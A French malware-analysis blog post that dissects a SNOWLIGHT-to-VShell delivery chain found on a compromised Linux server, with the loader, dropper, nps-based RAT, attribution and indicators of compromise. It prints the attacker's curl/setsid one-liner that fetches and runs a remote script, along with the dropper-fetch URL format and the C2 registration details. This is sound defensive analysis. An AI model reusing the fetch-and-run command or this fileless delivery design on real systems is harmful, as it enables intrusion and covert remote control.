---
title: "SNOWLIGHT & VShell : une chaîne de livraison C2 en trois étages"
date: 2026-07-10 12:00:00 +0200
description: "Un serveur Linux se fait trouer via un 0-day dans un module PrestaShop, et récupère un implant en trois étages : un loader shell qui fingerprint l'hôte, un minuscule dropper multi-architecture qui s'enregistre auprès du C2 sur une trame de 40 octets et exécute sa charge en mémoire sans toucher le disque, et un RAT Go obfusqué avec garble construit sur le framework de proxy nps. La livraison correspond à la chaîne SNOWLIGHT vers VShell."
tags: [malware, reverse, linux, c2, forensics]
lang: fr
ref: fileless-loader-nps-rat
permalink: /fr/articles/fileless-loader-nps-rat/
draft: false
---

# Introduction

Celui-là a commencé comme un incident et s'est transformé en terrier de lapin un week-end entier. Un serveur Linux s'est fait compromettre, l'équipe de réponse a fait son boulot, et je suis reparti avec une poignée de binaires attaquants et une question que je n'arrivais pas à lâcher : c'est quoi ce truc, comment il se met en place, et à qui il appartient.

Tout ce qui suit est de l'**analyse statique uniquement**, faite dans un conteneur Exegol isolé. Rien n'a été détoné contre un C2 vivant. Je le dis une fois clairement pour que personne n'ait de mauvaises idées : **le hack-back est illégal**, aucun serveur de commande et contrôle n'a été maltraité pendant la rédaction de ce write-up, et toutes les manipulations décrites ici se sont déroulées dans un labo contrôlé. C'est de la curiosité, pas une offre de service.

J'ai aussi gardé la victime complètement en dehors de tout ça - pas de noms, pas de hostnames, pas d'URL identifiant le client. La seule infrastructure nommée ici est celle de l'attaquant.

# Contexte

Un serveur Linux a été compromis sur environ trois jours fin mai 2026, dans un périmètre d'une centaine de machines. La box appartenait à une boîte d'hébergement et de développement web - techniquement affûtée côté IT, légère côté sécurité.

L'accès initial était la partie intéressante : un **0-day visant un module du CMS PrestaShop**, donnant l'exécution de commandes à distance sur le serveur. À partir de là l'attaquant a tiré des secrets applicatifs (clés d'API, identifiants de base de données), lu des données sensibles dans les bases, et installé de la persistance. La machine était trop compromise pour qu'on puisse encore lui faire confiance, donc elle a été reconstruite de zéro et la stack durcie. Mon boulot ici reprend après ça, avec le mécanisme de persistance qu'ils ont laissé derrière eux.

# La commande de persistance

La persistance tenait sur une ligne :

```bash
(curl -fsSL -m60 http://193[.]239[.]XXX[.]XXX:443/slt -o /tmp/.slt 2>/dev/null; \
 setsid sh /tmp/.slt </dev/null >/dev/null 2>/dev/null)
```

Trois gestes : récupérer un script depuis un serveur distant, le déposer dans un fichier temporaire caché, l'exécuter détaché et silencieux en arrière-plan. C'est cet endpoint `/slt` que j'ai tiré comme un fil.

![Est-ce que je devrais explorer le C2 ? Fais-le.](/assets/img/malware-chain/meme-explore-c2.png)

# Cartographier le C2

Avant de toucher au script, j'ai regardé où il pointait. Un petit passage Shodan sur l'adresse du C2 :

![Scan Shodan du serveur C2](/assets/img/malware-chain/01-shodan-c2.png)

Hong Kong, hébergé chez M247 (AS9009), deux ports ouverts : `443` et `9191`. Le port `9191` répond `401 Unauthorized` avec une auth HTTP Basic - c'est la console web de nps, ce qui compte pour plus tard. Les deux ports sont derrière un NGINX. Donc le « C2 » est un serveur nps avec un front web, ce qui est déjà un indice fort sur ce que va être la charge.

# Étage 1 - le loader

`/slt` est un script shell. Le voici :

![Le script shell du loader](/assets/img/malware-chain/03-loader-sh.png)

C'est un loader compact et bien foutu. En le déroulant :

- Il trouve un répertoire inscriptible en testant au `touch` `/usr/local/bin`, `/usr/libexec` et `/usr/bin`, puis `cd` dans le premier qui passe, et l'ajoute au `PATH`.
- Il construit quatre URL de téléchargement, une par cible Linux - `l64`, `l32`, `a64`, `a32` - toutes pointant sur le C2 avec une query paramétrée :

```
http://193[.]239[.]XXX[.]XXX:443/?h=<ip-c2>&p=443&t=tcp&a=l64&stage=true
```

- `h=` est l'IP du C2, `p=` le port, `t=` le transport, `a=` l'architecture.
- Il lit `uname -m` et mappe l'hôte vers la bonne URL : `x86_64` → `l64`, `i386`/`i686` → `l32`, `aarch64` → `a64`, `armv7l` → `a32`. Puis il récupère l'étage suivant avec ce qui traîne sur la box - `curl`, avec un repli sur `wget`, puis sur un one-liner `python` `urllib`.
- Il fait un `chmod +x` sur le téléchargement et le lance en `nohup` et en arrière-plan depuis le répertoire où il a atterri.

Le loader ne référence que quatre architectures Linux, mais comme le C2 sert ce que tu demandes dans `a=`, tu peux aussi tirer les builds **Windows** à la main avec `a=w32` et `a=w64`. Donc je l'ai fait - les six.

![ls et file sur les six droppers](/assets/img/malware-chain/02-droppers-file.png)

Six petits binaires, 3 à 11 Ko, non strippés : ELF pour ARM, aarch64, x86 et x86-64, plus deux builds PE Windows. Ce sont les **droppers**, pas la charge - le boulot du loader se résume à choisir le bon et à le lancer.

![Creuser le reverse, ou clore le dossier ?](/assets/img/malware-chain/meme-two-buttons.png)

# Étage 2 - le dropper (SNOWLIGHT)

Le dropper, c'est là que le savoir-faire apparaît. Reconstruit, il fait ceci :

![Logique simplifiée du dropper](/assets/img/malware-chain/04-dropper-logic.png)

1. **Fingerprint l'hôte plus en profondeur** - architecture CPU et détails réseau.
2. **S'enregistre auprès du C2 via une trame de 40 octets** sur le port 443, envoyée en trois `send()` distincts : un tag d'architecture de 6 octets complété par des espaces (`"l64   "`), un port de 2 octets en big-endian (`443` = `0x01BB`), et l'IP du C2 sur 32 octets en ASCII complété par des NUL.
3. **Reçoit la vraie charge** depuis le C2 par HTTP en clair.
4. **Alloue de la mémoire anonyme RWX** (`mmap`) et exécute la charge **sans fichier** - rien n'est écrit sur le disque.
5. **Masque le processus** avec `prctl(PR_SET_NAME)`, se renommant `[kworker/2]` pour passer pour un thread noyau légitime dans une liste de processus.

Pour tirer les charges sans exécuter de code attaquant, j'ai écrit un petit émulateur de ce handshake et demandé au C2 chaque architecture :

![L'émulateur de handshake récupérant les charges de l'étage 2](/assets/img/malware-chain/05-handshake-stage2.png)

L'enregistrement de 40 octets se décode exactement comme prévu (`6c 36 34 20 20 20` = `"l64   "`, `01 bb` = 443, puis l'IP), et le C2 m'a renvoyé sans broncher une charge d'environ 7,9 Mo par architecture. Ce sont les binaires de second étage, et leurs empreintes sont dans les IOC plus bas.

# Étage 3 - la charge (VShell)

La charge est un gros binaire Go, lié statiquement et strippé, obfusqué avec **garble**. Les noms de symboles sont manglés et les infos de build effacées, mais garble laisse les littéraux de chaînes intacts par défaut, et ce sont les chaînes qui trahissent : le vocabulaire de multiplexage et de bridge (`the web_user may have been occupied!`, le handshake bridge/`vKey`, les chaînes de ping/health-check `nps-mux`) c'est du **nps** - le framework chinois de proxy intranet `ehang-io/nps` - transformé en RAT.

![Beacon VShell simplifié](/assets/img/malware-chain/06-vshell-beacon.png)

- Processus apparent : `[kworker/2]`, le même masque que le dropper.
- Résident en mémoire uniquement - sans fichier.
- Un beacon **chiffré** vers le C2 sur le 443, clé par du matériel échangé à la connexion initiale (donc la crypto en live n'est pas récupérable statiquement).
- Le jeu de fonctionnalités de nps, armé : un **proxy SOCKS5** TCP/UDP pour pivoter dans le réseau interne, l'exécution de **shell** à distance, l'**upload/download de fichiers**, et le **pivot réseau** interne.

# La chaîne, de bout en bout

```
   Victime (Linux)                         C2  (HK / M247 / nps)
   ───────────────                         ────────────────────
   curl /slt  ───────────────────────────► sert loader.sh          (en clair)
   lance loader : uname -m, fingerprint OS
   GET /?a=<arch>&stage=true ─────────────► sert le dropper SNOWLIGHT (en clair)
   lance dropper :
     enregistrement 40 octets (3× send) ──► bridge C2, port 443
     fingerprint OS plus poussé + enregistre
     reçoit la charge ◄─────────────────────  VShell, par architecture
     mmap RWX + exécute (sans fichier)
     prctl → [kworker/2]
   beacon VShell ◄──── tunnel chiffré ─────► shell distant · pivot SOCKS5 · fichiers
```

Trois étages, chacun avec un seul boulot : le loader fingerprint et sélectionne, le dropper s'enregistre et exécute la charge depuis la mémoire, la charge maintient le tunnel chiffré et transforme l'hôte en point d'appui.

# Attribution

La chaîne **SNOWLIGHT → VShell** est bien documentée, et c'est une combinaison utilisée par plusieurs clusters APT liés à la Chine ; les premières traces de ce genre de chaîne remontent à 2024. Les TTP de livraison ici - le loader `/slt` en clair, la récupération du dropper paramétrée par architecture, l'enregistrement de 40 octets, le masque sans fichier `mmap`+`prctl` - collent avec ces rapports.

Deux notes d'honnêteté, parce que l'attribution c'est là qu'il est le plus facile d'en faire trop :

- Ce que les binaires **prouvent**, c'est nps : les chaînes `nps-mux` et nps `bridge`/`web_user` sont mot pour mot. Ça, c'est de la preuve dure.
- Le rattachement à la famille **VShell** repose sur un comportement de campagne correspondant aux rapports publics SNOWLIGHT/VShell, pas sur un diff au niveau du code contre un échantillon VShell publié. Je suis confiant sur la chaîne ; traitez l'étiquette de famille exacte comme hautement probable plutôt que prouvée.

Les détails d'attribution ont été transmis aux gens dont c'est le métier. C'est aussi loin que je l'emmènerai ici.

# Ce que je n'ai pas réussi à obtenir

L'analyse statique a un plafond, et je préfère le nommer que le maquiller. La **configuration du C2 en live** - la clé du beacon, les canaux secondaires éventuels, les paramètres opérateur - est négociée et déchiffrée à l'exécution, donc elle n'est pas récupérable depuis les binaires. La tirer demanderait une détonation contrôlée dans un labo isolé, idéalement contre mon propre serveur nps. C'est l'étape logique suivante et c'est hors scope pour une passe purement statique.

# Indicateurs de compromission

**Réseau**

- C2 : `193.239.86.140:443` (aussi `:9191`, console web nps derrière HTTP Basic / NGINX)
- Hébergement : M247 (AS9009), Hong Kong
- Endpoint du loader : `GET /slt` ; récupération du dropper : `GET /?h=<ip>&p=443&t=tcp&a=<arch>&stage=true`

**Artefacts hôte**

- Persistance : `curl … /slt -o /tmp/.slt; setsid sh /tmp/.slt`
- Nom de fichier du dropper sur disque : `8a1736b5tcp` (depuis le loader)
- Masque de processus : `[kworker/2]` via `prctl(PR_SET_NAME)`
- Exécution sans fichier : `mmap` anonyme RWX, aucune charge sur le disque
- Enregistrement C2 : trame de 40 octets, 3× `send()` (tag d'arch / port big-endian / IP complétée par des NUL)

**Empreintes des charges de l'étage 2 (SHA-256)**

- `l64` : `a4be8f430cae6901068262ec78788a1fa0ae227397efcb02a4465eedae541795`
- `l32` : `83f5a5efa76137601674025d65a6846cc5cb55722fc663795d6702aecdcf16ea`

**Empreintes de la charge**

- Go obfusqué avec garble ; chaînes nps / nps-mux (`the web_user may have been occupied!`, `mux: ping time out`)

**Comportements mappés (MITRE ATT&CK, abrégé)**

- Exécution réflective / en mémoire - T1620
- Masquage en thread noyau - T1036
- Transfert d'outil entrant - T1105
- Proxy interne / pivot SOCKS - T1090.001
- C2 en couche applicative, canal chiffré - T1071, T1573
- Persistance via boot/logon ou service - T1543

---

*Reverse engineering statique, mené avec l'aide de l'IA ; chaque affirmation vient des binaires et des réponses du C2 lui-même, et les limites d'attribution sont posées comme telles. Aucun échantillon n'a été exécuté et aucun C2 n'a été touché.*
